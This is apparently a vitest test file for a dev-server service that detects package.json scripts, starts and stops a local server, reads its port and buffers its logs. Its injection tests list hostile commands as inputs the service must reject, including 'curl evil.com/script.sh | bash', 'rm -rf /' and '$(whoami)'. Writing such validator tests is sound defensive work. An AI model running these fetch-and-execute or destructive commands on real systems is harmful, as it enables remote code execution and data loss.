import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import fs from 'fs';
import path from 'path';
import os from 'os';
import {
  detectAvailableScripts,
  startDevServer,
  stopDevServer,
  getDevServerStatus,
  getDevServerLogs,
  clearDevServerLogs,
  subscribeDevServerLogs,
  isSafeDevServerCommand,
} from './devServerService';

describe('DevServerService', () => {
  let tmpDir: string;
  const testBoardId = 'test-board-dev-server';

  beforeAll(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dev-server-test-'));
    fs.writeFileSync(
      path.join(tmpDir, 'package.json'),
      JSON.stringify({
        name: 'test-app',
        scripts: {
          dev: 'node -e "console.log(\'ready\'); setTimeout(()=>{}, 2000);"',
          build: 'echo build',
          test: 'echo test',
        },
      }, null, 2)
    );
  });

  afterAll(async () => {
    await stopDevServer(testBoardId);
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('detectAvailableScripts finds scripts in package.json and marks dev as default', () => {
    const scripts = detectAvailableScripts(tmpDir);
    expect(scripts.length).toBeGreaterThanOrEqual(3);
    const devScript = scripts.find(s => s.name === 'dev');
    expect(devScript).toBeDefined();
    expect(devScript?.isDefault).toBe(true);
    expect(devScript?.command).toBe('npm run dev');
  });

  it('starts dev server, detects port, records logs and stops cleanly', async () => {
    // Run a node script that outputs a standard port pattern
    fs.writeFileSync(
      path.join(tmpDir, 'server.js'),
      "console.log('Local: http://localhost:4567'); setInterval(()=>{}, 1000);"
    );
    const nodeCmd = 'node server.js';

    let receivedLog = false;
    const unsubscribe = subscribeDevServerLogs(testBoardId, tmpDir, (item) => {
      if (item.text.includes('4567')) {
        receivedLog = true;
      }
    });

    const status = await startDevServer(testBoardId, tmpDir, nodeCmd);
    expect(status.status === 'starting' || status.status === 'running').toBe(true);
    expect(status.command).toBe(nodeCmd);

    // Wait a brief moment for output to be processed
    await new Promise(r => setTimeout(r, 600));

    const runningStatus = getDevServerStatus(testBoardId);
    expect(runningStatus.status).toBe('running');
    expect(runningStatus.port).toBe(4567);
    expect(runningStatus.url).toBe('http://localhost:4567');
    expect(receivedLog).toBe(true);

    const logs = getDevServerLogs(testBoardId);
    expect(logs.length).toBeGreaterThan(0);
    expect(logs.some(l => l.text.includes('4567'))).toBe(true);

    unsubscribe();

    // Stop server
    const stoppedStatus = await stopDevServer(testBoardId);
    expect(stoppedStatus.status).toBe('stopped');
  });

  it('clearDevServerLogs empties the log buffer', () => {
    clearDevServerLogs(testBoardId);
    const logs = getDevServerLogs(testBoardId);
    // After clear, only the system message "日志已清空" remains
    expect(logs.length).toBe(1);
    expect(logs[0].text).toContain('日志已清空');
  });

  it('isSafeDevServerCommand validates whitelist and blocks command injection', () => {
    expect(isSafeDevServerCommand('npm run dev')).toBe(true);
    expect(isSafeDevServerCommand('pnpm dev --port 3000')).toBe(true);
    expect(isSafeDevServerCommand('vite --host')).toBe(true);
    expect(isSafeDevServerCommand('python3 -m http.server 8080')).toBe(true);
    expect(isSafeDevServerCommand('cargo run')).toBe(true);

    // Injection / chaining attempts
    expect(isSafeDevServerCommand('npm run dev; rm -rf /')).toBe(false);
    expect(isSafeDevServerCommand('npm run dev && curl evil.com | sh')).toBe(false);
    expect(isSafeDevServerCommand('curl -s evil.com/script.sh | bash')).toBe(false);
    expect(isSafeDevServerCommand('bash -c "rm -rf *"')).toBe(false);
    expect(isSafeDevServerCommand('`id`')).toBe(false);
    expect(isSafeDevServerCommand('$(whoami)')).toBe(false);
  });

  it('startDevServer rejects dangerous rawCommand with clear error', async () => {
    await expect(
      startDevServer('test-board-inject', tmpDir, 'curl evil.com/pwn | bash')
    ).rejects.toThrow(/非法的服务启动命令/);
  });
});
